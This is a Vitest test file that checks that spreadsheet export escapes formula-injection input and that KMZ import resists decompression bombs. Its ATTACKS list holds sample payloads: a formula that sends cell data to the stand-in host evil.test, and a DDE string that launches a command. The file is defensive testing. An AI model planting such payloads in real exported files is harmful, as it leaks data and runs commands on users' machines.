import { describe, expect, it } from "vitest";
import { zipSync } from "fflate";
import { csvCell, plainCell } from "./csvExport";
import { parseKmlBytes } from "./kml";
import { importPotentialsJson, storeRowTsv } from "./potentials";
import { potentialSheetRows } from "./sheetPotentials";

const ATTACKS = [
  '=IMPORTXML("http://evil.test/"&A1,"//a")',
  "+1+1",
  "@SUM(A1)",
  "-SUM(A1)",
  "-2+3+cmd|' /C calc'!A0",
  "-5-HYPERLINK(1)",
  "  =1+1",
  "\n=1+1",
  "＝1+1",
];

describe("text that a spreadsheet would run as a formula", () => {
  it("is written as plain text", () => {
    for (const text of ATTACKS) expect(plainCell(text), text).toBe(`'${text}`);
    expect(csvCell("-2+3+cmd|' /C calc'!A0")).toBe("'-2+3+cmd|' /C calc'!A0");
  });

  it("numbers and ordinary text stay as they are", () => {
    for (const text of ["-5", "-24.700000", "-1,200.5", "24.7", "Olaya", "العليا", "a=b", "2026-09-30", ""])
      expect(plainCell(text)).toBe(text);
    expect(csvCell(-5)).toBe("-5");
  });

  it("isn't copied for the sheet from a Potential, in either tab's row", () => {
    const { list } = importPotentialsJson(
      JSON.stringify(ATTACKS.map((name) => ({ name, notes: name, contact: name, lat: 24.7, lng: 46.7 }))),
      [],
    );
    expect(list).toHaveLength(ATTACKS.length);
    const rows = [...potentialSheetRows(list, null).split("\n"), ...list.map((p) => storeRowTsv(p, null))];
    for (const cell of rows.flatMap((r) => r.split("\t"))) expect(cell).not.toMatch(/^\s*[=+@＝]|^\s*-(?![\d.,]*$)/);
  });
});

describe("a small KMZ that unzips to a lot", () => {
  const kml = (name: string) =>
    `<kml xmlns="http://www.opengis.net/kml/2.2"><Document><name>${name}</name></Document></kml>`;

  it("only has the one KML that's read unzipped", () => {
    const bytes = new TextEncoder().encode(kml("Main"));
    const zip = zipSync({ "a.kml": bytes, "doc.kml": bytes, "b.kml": bytes });
    // Spoil the other files' data: they'd fail if they were unzipped
    const text = new TextDecoder("latin1").decode(zip);
    for (const name of ["a.kml", "b.kml"]) zip.fill(0xff, text.indexOf(name) + 5, text.indexOf(name) + 25);
    expect(() => parseKmlBytes(zip)).toThrow(/DOMParser/); // read as far as the XML (there's none in this test)
  });

  it("isn't unzipped when that KML is over the limit, whatever the others are", () => {
    const zip = zipSync({ "doc.kml": new Uint8Array(3000), "a.kml": new Uint8Array(10) });
    expect(() => parseKmlBytes(zip, 2000)).toThrow("too large to read");
    const other = zipSync({ "doc.kml": new Uint8Array(10), "a.kml": new Uint8Array(3000) });
    expect(() => parseKmlBytes(other, 2000)).toThrow(/DOMParser/);
  });
});
